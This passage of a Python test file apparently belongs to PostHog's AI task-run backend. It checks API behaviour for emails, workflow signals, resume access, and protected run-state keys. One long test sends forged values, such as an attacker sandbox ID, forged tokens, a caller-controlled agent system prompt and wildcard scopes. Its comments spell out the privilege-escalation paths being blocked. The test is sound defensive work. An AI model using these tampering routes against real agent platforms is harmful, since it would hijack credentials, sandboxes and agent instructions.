    )
    @patch("products.tasks.backend.facade.api._post_slack_update_for_pr")
    @patch("products.tasks.backend.models.TaskRun.emit_progress_event")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("posthog.tasks.email.send_wizard_pr_ready_email.delay")
    def test_onboarding_pr_url_only_emails_for_matching_github_pull_request(
        self,
        _case_name: str,
        pr_url: str,
        mock_send_wizard_pr_ready_email: MagicMock,
        _mock_publish_stream_state_event: MagicMock,
        _mock_emit_progress_event: MagicMock,
        _mock_post_slack_update_for_pr: MagicMock,
    ) -> None:
        task, run = self._create_run_for_origin(Task.OriginProduct.ONBOARDING)

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"output": {"pr_url": pr_url}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_not_called()
        task.refresh_from_db()
        task_state = task.state or {}
        self.assertNotIn("pr_ready_email_queued_at", task_state)
        self.assertNotIn("pr_ready_email_sent_at", task_state)

    @parameterized.expand([(Task.OriginProduct.USER_CREATED,), (Task.OriginProduct.SLACK,)])
    @patch("products.tasks.backend.facade.api._post_slack_update_for_pr")
    @patch("products.tasks.backend.models.TaskRun.emit_progress_event")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("posthog.tasks.email.send_wizard_pr_ready_email.delay")
    def test_pr_ready_email_is_only_for_onboarding_runs(
        self,
        origin_product: Task.OriginProduct,
        mock_send_wizard_pr_ready_email: MagicMock,
        _mock_publish_stream_state_event: MagicMock,
        _mock_emit_progress_event: MagicMock,
        _mock_post_slack_update_for_pr: MagicMock,
    ) -> None:
        task, run = self._create_run_for_origin(origin_product)

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
                {"output": {"pr_url": "https://github.com/posthog/posthog-js/pull/1"}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_not_called()
        task.refresh_from_db()
        task_state = task.state or {}
        self.assertNotIn("pr_ready_email_queued_at", task_state)
        self.assertNotIn("pr_ready_email_sent_at", task_state)

    @patch("products.tasks.backend.facade.api._post_slack_update_for_pr")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("posthog.tasks.email.send_wizard_pr_ready_email.delay")
    def test_set_output_for_onboarding_pr_url_enqueues_pr_ready_email_once(
        self,
        mock_send_wizard_pr_ready_email: MagicMock,
        _mock_publish_stream_state_event: MagicMock,
        _mock_post_slack_update_for_pr: MagicMock,
    ) -> None:
        task, run = self._create_run_for_origin(Task.OriginProduct.ONBOARDING)
        pr_url = "https://github.com/posthog/posthog-js/pull/1"

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
                {"output": {"pr_url": pr_url}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_called_once_with(str(run.id))
        task.refresh_from_db()
        task_state = task.state or {}
        self.assertEqual(task_state["pr_ready_email_pr_url"], pr_url)
        self.assertIn("pr_ready_email_queued_at", task_state)

        with self.captureOnCommitCallbacks(execute=True):
            response = self.client.patch(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/set_output/",
                {"output": {"pr_url": pr_url}},
                format="json",
            )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_send_wizard_pr_ready_email.assert_called_once_with(str(run.id))

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_update_run_status_publishes_stream_state_event(self, mock_signal, mock_publish_stream_state_event):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "completed"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_signal.assert_called_once()
        mock_publish_stream_state_event.assert_called_once()

    @parameterized.expand(
        [
            ("written", {}, {"state": {ENDED_BY_STALE_SWEEP_STATE_KEY: "heartbeat"}}, None),
            (
                "removed",
                {ENDED_BY_STALE_SWEEP_STATE_KEY: "heartbeat"},
                {"state": {}, "state_remove_keys": [ENDED_BY_STALE_SWEEP_STATE_KEY]},
                "heartbeat",
            ),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_patch_cannot_change_the_stale_sweep_mark(self, _name, state, body, kept, _mock_publish):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, state=state)

        response = self.client.patch(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/", body, format="json")

        run.refresh_from_db()
        assert response.status_code == status.HTTP_200_OK
        assert run.state.get(ENDED_BY_STALE_SWEEP_STATE_KEY) == kept

    @parameterized.expand(
        [
            ("a_listed_client_key", {"fast_mode": True}, 0, []),
            ("a_key_nobody_lists", {"made_up_key": 1}, 1, [["made_up_key"]]),
            ("a_protected_key_dropped_before_the_count", {"sandbox_id": "sb-other"}, 0, []),
            ("a_key_that_is_not_a_plain_name", {"someone@example.com": 1}, 1, [[]]),
        ]
    )
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_patch_counts_and_logs_state_keys_outside_the_listed_set(
        self, _name, state, expected_count, expected_logged_keys, _mock_publish
    ):
        run = TaskRun.objects.create(task=self.create_task(), team=self.team, status=TaskRun.Status.IN_PROGRESS)
        metric, sample = "posthog_tasks_run_state_patch_unlisted_keys_total", {"caller": "client"}
        before = REGISTRY.get_sample_value(metric, sample) or 0

        with capture_logs() as logs:
            response = self.client.patch(
                f"/api/projects/@current/tasks/{run.task_id}/runs/{run.id}/", {"state": state}, format="json"
            )

        assert response.status_code == status.HTTP_200_OK
        assert (REGISTRY.get_sample_value(metric, sample) or 0) - before == expected_count
        logged_keys = [entry["keys"] for entry in logs if entry["event"] == "task_run_state_patch_unlisted_keys"]
        assert logged_keys == expected_logged_keys

    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_patch_cannot_mutate_protected_credential_state_keys(self, _mock_publish):
        trial_context = {"version": 1, "launch_id": "synthetic-launch"}
        trial_private = {"reports": {"synthetic-report": {"title": "Saved finding"}}}
        egress_probe = {
            "execution_id": "synthetic-execution",
            "sandbox_id": "sb-egress",
            "workflow_run_id": "wf-egress",
        }
        credential_target = self.create_organization_user("credential-target")
        task = self.create_task()
        system_prompt = {"type": "preset", "preset": "claude_code", "append": "Server-owned instructions"}
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={
                "scout_trial": trial_context,
                "scout_trial_private": trial_private,
                "github_credential_source": "caller_token",
                "loop_id": "server-loop-id",
                "include_live_context": False,
                "analytics_query_context": [],
                "sandbox_oauth_token_ids": ["server-token-id"],
                "resume_from_run_id": "server-resume-id",
                "systemPrompt": system_prompt,
                "claude_model_access": "own-subscription",
                "claude_subscription_user_id": self.user.id,
                "pr_authorship_mode": "user",
                "sandbox_id": "sb-real",
                "agent_egress_probe": egress_probe,
                "agent_egress_git_reads": True,
                "github_api_read_access": {"repositories": []},
                "sandbox_cpu_cores": 2,
                "sandbox_memory_gb": 8,
                "sandbox_ttl_seconds": 1800,
                "inactivity_timeout_seconds": 600,
                "use_modal_vm_sandbox": False,
                "sandbox_template": "default_base",
                "custom_image_id": "img-server",
                "agent_otel_telemetry_enabled": False,
                "sandbox_event_ingest_enabled": False,
                "overlap_clone_boot_enabled": False,
                "stream_presence_gated": True,
                "stream_thin_tail": True,
                "snapshot_external_id": "im-real",
                "snapshot_kind": "directory",
                "snapshot_mount_path": "/tmp",
                "same_run_resume": True,
                "same_run_resume_idle": False,
                "handoff_resumed": True,
                "handoff_resume_idle": False,
                "workflow_id": "wf-real",
                "pending_dispatch": {"workflow_id_prefix": "review-real", "create_pr": True},
                "sandbox_gone": False,
                "ai_stage": "research",
                "ai_agent_name": "signals-scout-errors",
                "self_driving_head_branch": "posthog-self-driving/real-3f9a2c",
                "runtime_adapter": "claude",
                "provider": "anthropic",
                "model": "claude-sonnet-5",
                "reasoning_effort": "low",
                "service_tier": "default",
                "rtk_effective": True,
                "benjamin_effective": True,
                "usage_metrics_recorded": True,
                "analysis_target_repository": "posthog/posthog",
                "analysis_target_custom_image_id": "img-real",
                "analysis_target_custom_image_name": "real-image",
                "task_summary": "Current summary",
                "prior_run_summary": "Prior summary",
                "task_tags": ["current-tag"],
                "prior_run_tags": ["prior-tag"],
                "interaction_origin": "slack",
                "slack_actor_user_id": self.user.id,
                "slack_actor_slack_user_id": "U_ORIGINAL_ACTOR",
                "slack_progress_message_ts": "1700000000.000100",
                "run_source": "manual",
                "caller_ends_run": True,
            },
        )

        # A caller cannot escalate to the creator's integration, flip authorship, repoint the
        # credential-propagation target at a sandbox they control, inflate the run's compute /
        # lifetime to provision an oversized, long-lived sandbox, turn the run into a wizard run
        # (which would mint a write-scoped wizard token into the sandbox), change rollout
        # decisions, change resume state or snapshot metadata, repoint the run at another
        # team's Temporal workflow, or steer an orphan re-dispatch (workflow ID prefix / MCP
        # scopes) via pending_dispatch, or repoint the run at a costlier model (which for a run
        # routed to an unbilled gateway product is free spend). Nor can a caller stamp a
        # workflow-owned terminal reason marker, which would make a genuine FAILED run read as a
        # timeout and skip its Slack error card, or forge the Slack actor, run source, or progress card ts. Non-protected
        # keys still merge.
        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {
                "state": {
                    "scout_trial": {"version": 2},
                    "scout_trial_private": {"reports": {}},
                    "github_credential_source": "server_integration",
                    "loop_id": None,
                    "include_live_context": True,
                    "analytics_query_context": [{"kind": "private"}],
                    "sandbox_oauth_token_ids": ["forged-token-id"],
                    "resume_from_run_id": "caller-resume-id",
                    "systemPrompt": "Caller-controlled instructions",
                    "claude_model_access": "posthog-gateway",
                    "claude_subscription_user_id": self.user.id + 1,
                    "pr_authorship_mode": "bot",
                    "sandbox_id": "sb-attacker",
                    "agent_egress_probe": {"sandbox_id": "sb-attacker"},
                    "agent_egress_git_reads": False,
                    "github_api_read_access": {"repositories": [{"repository": "example/foreign"}]},
                    "sandbox_cpu_cores": 128,
                    "sandbox_memory_gb": 512,
                    "sandbox_ttl_seconds": 86400,
                    "inactivity_timeout_seconds": 86400,
                    "wizard_config": {},
                    "use_modal_vm_sandbox": True,
                    # a VM template here would boot a Docker-capable box past the VM gate
                    "sandbox_template": "vm_base",
                    "custom_image_id": "img-caller",
                    "agent_otel_telemetry_enabled": True,
                    "sandbox_event_ingest_enabled": True,
                    "overlap_clone_boot_enabled": True,
                    "stream_presence_gated": False,
                    "stream_thin_tail": False,
                    "snapshot_external_id": "im-attacker",
                    "snapshot_pending_delete_external_id": "im-another-teams-image",
                    "snapshot_kind": "directory",
                    "snapshot_mount_path": "/tmp/workspace",
                    "same_run_resume": False,
                    "same_run_resume_idle": True,
                    "handoff_resumed": False,
                    "handoff_resume_idle": True,
                    "workflow_id": "wf-another-teams-workflow",
                    "pending_dispatch": {"workflow_id_prefix": "attacker", "posthog_mcp_scopes": ["*"]},
                    "timed_out_inactivity": True,
                    "timed_out_wall_clock": True,
                    "sandbox_gone": True,
                    "stopped_before_turn_closed": True,
                    # implementation provenance is what the self-driving review carve-outs trust
                    "ai_stage": "implementation",
                    # a forged agent name bills this run's spend to another agent
                    "ai_agent_name": "signals-scout-general",
                    # the stamped branch is the unforgeable run->PR link; a writable value re-aims it
                    "self_driving_head_branch": "posthog-self-driving/attacker-000000",
                    # a writable access list widens what the run's GitHub token can write to
                    "github_access_repositories": ["attacker/attacker"],
                    "runtime_adapter": "codex",
                    "provider": "openai",
                    "model": "claude-opus-4-8",
                    "reasoning_effort": "high",
                    # the premium queue costs more; a writable tier is a spend escalation
                    "service_tier": "priority",
                    "rtk_effective": False,
                    "benjamin_effective": False,
                    "usage_metrics_recorded": False,
                    # server-stamped analysis attribution; a forged value would
                    # misattribute the captured activity event to another repository / image
                    "analysis_target_repository": "attacker/attacker",
                    "analysis_target_custom_image_id": "img-attacker",
                    "analysis_target_custom_image_name": "attacker-image",
                    "task_summary": "Forged summary",
                    "prior_run_summary": "Forged prior summary",
                    "task_tags": ["forged-tag"],
                    "prior_run_tags": ["forged-prior-tag"],
                    "interaction_origin": "desktop",
                    "slack_actor_user_id": credential_target.id,
                    "slack_actor_slack_user_id": "U_OTHER_ACTOR",
                    "slack_progress_message_ts": "1700000000.999999",
                    "run_source": "signal_report",
                    "caller_ends_run": False,
                    "end_run_when_done": True,
                    "dev_stack_preview": {"port": 8080, "sandbox_id": "sb-real"},
                    "scratch": "ok",
                }
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        assert run.state["claude_model_access"] == "own-subscription"
        assert run.state["claude_subscription_user_id"] == self.user.id
        assert run.state["analytics_query_context"] == []
        assert run.state["resume_from_run_id"] == "server-resume-id"
        assert run.state["sandbox_oauth_token_ids"] == ["server-token-id"]
        assert run.state["github_credential_source"] == "caller_token"
        assert run.state["loop_id"] == "server-loop-id"
        assert run.state["include_live_context"] is False
        assert run.state["pr_authorship_mode"] == "user"
        assert "dev_stack_preview" not in run.state
        assert run.state["sandbox_id"] == "sb-real"
        assert run.state["agent_egress_probe"] == egress_probe
        assert run.state["agent_egress_git_reads"] is True
        assert run.state["github_api_read_access"] == {"repositories": []}
        assert run.state["sandbox_cpu_cores"] == 2
        assert run.state["sandbox_memory_gb"] == 8
        assert run.state["sandbox_ttl_seconds"] == 1800
        assert run.state["inactivity_timeout_seconds"] == 600
        assert "wizard_config" not in run.state  # caller cannot mark a run as a wizard run
        assert run.state["use_modal_vm_sandbox"] is False
        assert run.state["sandbox_template"] == "default_base"
        assert run.state["custom_image_id"] == "img-server"
        assert run.state["agent_otel_telemetry_enabled"] is False
        assert run.state["sandbox_event_ingest_enabled"] is False
        assert run.state["overlap_clone_boot_enabled"] is False
        assert run.state["stream_presence_gated"] is True
        assert run.state["stream_thin_tail"] is True
        assert run.state["snapshot_external_id"] == "im-real"
        assert "snapshot_pending_delete_external_id" not in run.state
        assert run.state["snapshot_kind"] == "directory"
        assert run.state["snapshot_mount_path"] == "/tmp"
        assert run.state["same_run_resume"] is True
        assert run.state["same_run_resume_idle"] is False
        assert run.state["handoff_resumed"] is True
        assert run.state["handoff_resume_idle"] is False
        assert run.state["ai_agent_name"] == "signals-scout-errors"
        assert run.state["workflow_id"] == "wf-real"
        assert run.state["pending_dispatch"] == {"workflow_id_prefix": "review-real", "create_pr": True}
        assert "timed_out_inactivity" not in run.state  # caller cannot forge a timeout reason
        assert "timed_out_wall_clock" not in run.state
        assert "stopped_before_turn_closed" not in run.state
        assert run.state["sandbox_gone"] is False
        assert run.state["ai_stage"] == "research"  # cannot forge implementation provenance
        assert run.state["self_driving_head_branch"] == "posthog-self-driving/real-3f9a2c"
        assert "github_access_repositories" not in run.state
        assert run.state["runtime_adapter"] == "claude"
        assert run.state["provider"] == "anthropic"
        assert run.state["model"] == "claude-sonnet-5"
        assert run.state["reasoning_effort"] == "low"
        assert run.state["service_tier"] == "default"
        assert run.state["rtk_effective"] is True
        assert run.state["benjamin_effective"] is True
        assert run.state["usage_metrics_recorded"] is True
        assert run.state["analysis_target_repository"] == "posthog/posthog"  # cannot forge attribution
        assert run.state["analysis_target_custom_image_id"] == "img-real"
        assert run.state["analysis_target_custom_image_name"] == "real-image"
        assert run.state["task_summary"] == "Current summary"
        assert run.state["prior_run_summary"] == "Prior summary"
        assert run.state["task_tags"] == ["current-tag"]
        assert run.state["prior_run_tags"] == ["prior-tag"]
        assert run.state["interaction_origin"] == "slack"
        assert run.state["slack_actor_user_id"] == self.user.id
        assert run.state["slack_actor_slack_user_id"] == "U_ORIGINAL_ACTOR"
        assert run.state["slack_progress_message_ts"] == "1700000000.000100"
        assert run.state["run_source"] == "manual"
        assert run.state["caller_ends_run"] is True
        assert "end_run_when_done" not in run.state
        assert run.state["scratch"] == "ok"  # non-protected keys still merge
        assert run.state["systemPrompt"] == system_prompt
        assert run.state["scout_trial"] == trial_context
        assert run.state["scout_trial_private"] == trial_private
        assert run.state["analytics_query_context"] == []
        assert run.state["resume_from_run_id"] == "server-resume-id"
        assert run.state["sandbox_oauth_token_ids"] == ["server-token-id"]

        # Nor can a caller remove a protected key to force a fallback or unguarded path.
        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {
                "state": {},
                "state_remove_keys": [
                    "scout_trial",
                    "scout_trial_private",
                    "include_live_context",
                    "analytics_query_context",
                    "sandbox_oauth_token_ids",
                    "resume_from_run_id",
                    "resume_from_run_id",
                    "systemPrompt",
                    "claude_model_access",
                    "claude_subscription_user_id",
                    "github_credential_source",
                    "loop_id",
                    "agent_otel_telemetry_enabled",
                    "overlap_clone_boot_enabled",
                    "stream_presence_gated",
                    "stream_thin_tail",
                    "sandbox_id",
                    "agent_egress_probe",
                    "agent_egress_git_reads",
                    "github_api_read_access",
                    "use_modal_vm_sandbox",
                    "custom_image_id",
                    "snapshot_external_id",
                    "snapshot_kind",
                    "snapshot_mount_path",
                    "same_run_resume",
                    "same_run_resume_idle",
                    "handoff_resumed",
                    "handoff_resume_idle",
                    "workflow_id",
                    "pending_dispatch",
                    "sandbox_gone",
                    "runtime_adapter",
                    "provider",
                    "model",
                    "reasoning_effort",
                    "service_tier",
                    "rtk_effective",
                    "benjamin_effective",
                    "usage_metrics_recorded",
                    "analysis_target_repository",
                    "analysis_target_custom_image_id",
                    "analysis_target_custom_image_name",
                    "task_summary",
                    "prior_run_summary",
                    "task_tags",
                    "prior_run_tags",
                    "interaction_origin",
                    "slack_actor_user_id",
                    "slack_actor_slack_user_id",
                    "run_source",
                    "caller_ends_run",
                    "scratch",
                ],
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        assert run.state["claude_model_access"] == "own-subscription"
        assert run.state["claude_subscription_user_id"] == self.user.id
        assert run.state["github_credential_source"] == "caller_token"  # protected key survives removal
        assert run.state["loop_id"] == "server-loop-id"
        assert run.state["include_live_context"] is False
        assert run.state["agent_otel_telemetry_enabled"] is False  # protected key survives removal
        assert run.state["overlap_clone_boot_enabled"] is False
        assert run.state["stream_presence_gated"] is True  # protected key survives removal
        assert run.state["stream_thin_tail"] is True  # protected key survives removal
        assert run.state["sandbox_id"] == "sb-real"  # protected key survives removal
        assert run.state["agent_egress_probe"] == egress_probe
        assert run.state["agent_egress_git_reads"] is True
        assert run.state["github_api_read_access"] == {"repositories": []}
        assert run.state["use_modal_vm_sandbox"] is False  # protected key survives removal
        assert run.state["custom_image_id"] == "img-server"
        assert run.state["snapshot_external_id"] == "im-real"  # protected key survives removal
        assert run.state["snapshot_kind"] == "directory"  # protected key survives removal
        assert run.state["snapshot_mount_path"] == "/tmp"  # protected key survives removal
        assert run.state["same_run_resume"] is True
        assert run.state["same_run_resume_idle"] is False
        assert run.state["handoff_resumed"] is True
        assert run.state["handoff_resume_idle"] is False
        assert run.state["workflow_id"] == "wf-real"  # protected key survives removal
        assert run.state["pending_dispatch"] == {"workflow_id_prefix": "review-real", "create_pr": True}
        assert run.state["sandbox_gone"] is False  # protected key survives removal
        # Dropping the model posture is as good as repointing it: the processing context reads these
        # back with .get(), so an absent key silently falls back to the runtime's default rather than
        # the pin the server chose.
        assert run.state["runtime_adapter"] == "claude"  # protected key survives removal
        assert run.state["provider"] == "anthropic"  # protected key survives removal
        assert run.state["model"] == "claude-sonnet-5"  # protected key survives removal
        assert run.state["reasoning_effort"] == "low"  # protected key survives removal
        assert run.state["rtk_effective"] is True  # protected key survives removal
        assert run.state["benjamin_effective"] is True  # protected key survives removal
        assert run.state["usage_metrics_recorded"] is True  # protected key survives removal
        assert run.state["analysis_target_repository"] == "posthog/posthog"  # protected key survives removal
        assert run.state["analysis_target_custom_image_id"] == "img-real"
        assert run.state["analysis_target_custom_image_name"] == "real-image"
        assert run.state["task_summary"] == "Current summary"
        assert run.state["prior_run_summary"] == "Prior summary"
        assert run.state["task_tags"] == ["current-tag"]
        assert run.state["prior_run_tags"] == ["prior-tag"]
        assert run.state["interaction_origin"] == "slack"
        assert run.state["slack_actor_user_id"] == self.user.id
        assert run.state["slack_actor_slack_user_id"] == "U_ORIGINAL_ACTOR"
        assert run.state["run_source"] == "manual"
        assert run.state["caller_ends_run"] is True
        assert "scratch" not in run.state  # non-protected key removed
        assert run.state["systemPrompt"] == system_prompt
        assert run.state["scout_trial"] == trial_context
        assert run.state["scout_trial_private"] == trial_private
        assert run.state["analytics_query_context"] == []
        assert run.state["resume_from_run_id"] == "server-resume-id"
        assert run.state["sandbox_oauth_token_ids"] == ["server-token-id"]

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {
                "state_append": {
                    "agent_egress_probe": {"sandbox_id": "sb-attacker"},
                    "agent_egress_git_reads": False,
                    "github_api_read_access": {"repositories": [{"repository": "example/foreign"}]},
                    "include_live_context": True,
                    "analytics_query_context": [{"kind": "private"}],
                    "sandbox_oauth_token_ids": ["forged-token-id"],
                    "systemPrompt": "Caller-controlled instructions",
                    "scout_trial": {"version": 2},
                    "scout_trial_private": {"reports": {}},
                    "slack_actor_slack_user_id": ["U_OTHER_ACTOR"],
                    "scratch": "ok",
                }
            },
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        run.refresh_from_db()
        assert run.state["systemPrompt"] == system_prompt
        assert run.state["scout_trial"] == trial_context
        assert run.state["scout_trial_private"] == trial_private
        assert run.state["analytics_query_context"] == []
        assert run.state["resume_from_run_id"] == "server-resume-id"
        assert run.state["sandbox_oauth_token_ids"] == ["server-token-id"]
        assert run.state["scratch"] == ["ok"]
        assert run.state["include_live_context"] is False
        assert run.state["slack_actor_slack_user_id"] == "U_ORIGINAL_ACTOR"
        assert run.state["agent_egress_probe"] == egress_probe
        assert run.state["agent_egress_git_reads"] is True
        assert run.state["github_api_read_access"] == {"repositories": []}

    @patch("products.tasks.backend.facade.api.signal_workflow_completion")
    def test_update_run_status_to_completed_signals_workflow(self, mock_signal):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/",
            {"status": "completed"},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        mock_signal.assert_called_once()
        call_args = mock_signal.call_args
        self.assertEqual(call_args[0][1], "completed")
        self.assertIsNone(call_args[0][2])

        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)
        self.assertIsNotNone(run.completed_at)

    @parameterized.expand(
        [
            (None, False, False, status.HTTP_200_OK),
            ("manual", False, False, status.HTTP_200_OK),
            ("agent", True, True, status.HTTP_200_OK),
            ("agent", False, True, status.HTTP_403_FORBIDDEN),
            ("agent", True, False, status.HTTP_403_FORBIDDEN),
        ]
    )
    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    @patch("products.tasks.backend.facade.streams.reset_task_run_stream", return_value=True)
    def test_resume_in_cloud_checks_agent_run_access(
        self, run_source, flag_enabled, internal_team, expected_status, mock_reset_stream, mock_resume
    ):
        self.mock_feature_flag.side_effect = lambda flag, *_args, **_kwargs: (
            flag == "tasks" or (flag == "tasks-mcp-agent-run-start" and flag_enabled)
        )
        task = self.create_task(runtime=Task.Runtime.PI)
        run_state = {"pr_authorship_mode": "bot"}
        if run_source is not None:
            run_state["run_source"] = run_source
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state=run_state,
        )

        with patch("products.tasks.backend.presentation.views.api._is_internal_debug_team", return_value=internal_team):
            response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, expected_status)
        run.refresh_from_db()
        self.assertEqual(run.environment, TaskRun.Environment.CLOUD)
        if expected_status == status.HTTP_200_OK:
            self.assertEqual(run.status, TaskRun.Status.QUEUED)
            mock_reset_stream.assert_called_once_with(str(run.id), use_dedicated=False)
            mock_resume.assert_called_once_with(str(run.id), run.workflow_id)
        else:
            self.assertEqual(run.status, TaskRun.Status.COMPLETED)
            self.assertEqual(run.state, run_state)
            mock_reset_stream.assert_not_called()
            mock_resume.assert_not_called()

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    def test_resume_in_cloud_rejects_local_run(self, mock_resume):
        task = self.create_task(runtime=Task.Runtime.PI)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.LOCAL,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "bot"},
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["error"], "Only cloud runs can be resumed in cloud")
        run.refresh_from_db()
        self.assertEqual(run.environment, TaskRun.Environment.LOCAL)
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)
        mock_resume.assert_not_called()

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    def test_resume_in_cloud_rejects_a_finished_run_while_another_is_live(self, mock_resume):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "bot"},
        )
        TaskRun.objects.create(
            task=task, team=self.team, environment=TaskRun.Environment.CLOUD, status=TaskRun.Status.IN_PROGRESS
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, status.HTTP_409_CONFLICT)
        self.assertEqual(
            response.json()["error"],
            "This task already has a run in progress. Wait for it to finish or cancel it first.",
        )
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)
        mock_resume.assert_not_called()

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    def test_resume_in_cloud_rejects_user_authorship_without_github_identity_when_no_repo(self, mock_resume):
        task = self.create_task(created_by=self.user)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "user"},
        )
        stale = TaskRun.objects.create(
            task=task, team=self.team, environment=TaskRun.Environment.CLOUD, status=TaskRun.Status.IN_PROGRESS
        )
        TaskRun.objects.filter(id=stale.id).update(updated_at=django_timezone.now() - timedelta(days=2))

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["code"], "github_authorization_required")
        run.refresh_from_db()
        stale.refresh_from_db()
        self.assertEqual(run.environment, TaskRun.Environment.CLOUD)
        self.assertEqual(run.status, TaskRun.Status.COMPLETED)
        self.assertEqual(stale.status, TaskRun.Status.IN_PROGRESS)
        mock_resume.assert_not_called()

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    def test_resume_in_cloud_persists_user_integration_when_no_repo(self, mock_resume):
        task = self.create_task(created_by=self.user)
        user_integration = _grant_user_github_access(self.user)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "user"},
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        run.refresh_from_db()
        self.assertEqual(task.github_user_integration_id, user_integration.id)
        self.assertEqual(run.environment, TaskRun.Environment.CLOUD)
        self.assertEqual(run.status, TaskRun.Status.QUEUED)
        mock_resume.assert_called_once_with(str(run.id), run.workflow_id)

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    def test_resume_in_cloud_falls_back_to_team_integration_when_no_user_integration(self, mock_resume):
        integration = Integration.objects.create(team=self.team, kind="github", config={"access_token": "token"})
        task = self.create_task(created_by=self.user)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "user"},
        )

        response = self.client.post(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        run.refresh_from_db()
        self.assertEqual(task.github_integration_id, integration.id)
        self.assertIsNone(task.github_user_integration_id)
        self.assertEqual(run.state["pr_authorship_mode"], "bot")
        self.assertEqual(run.environment, TaskRun.Environment.CLOUD)
        self.assertEqual(run.status, TaskRun.Status.QUEUED)
        mock_resume.assert_called_once_with(str(run.id), run.workflow_id)

    @parameterized.expand(
        [
            ("with_error_type", {"error_type": "agent_declined"}, "agent_declined"),
            ("rate_limited", {"error_type": "upstream_rate_limited"}, "upstream_rate_limited"),
            ("gateway_usage_limit", {"error_type": "gateway_usage_limit"}, "gateway_usage_limit"),
            ("without_error_type", {}, None),
        ]
    )
    @patch("posthog.temporal.common.client.sync_connect")
    def test_update_run_status_to_failed_signals_workflow_with_error(
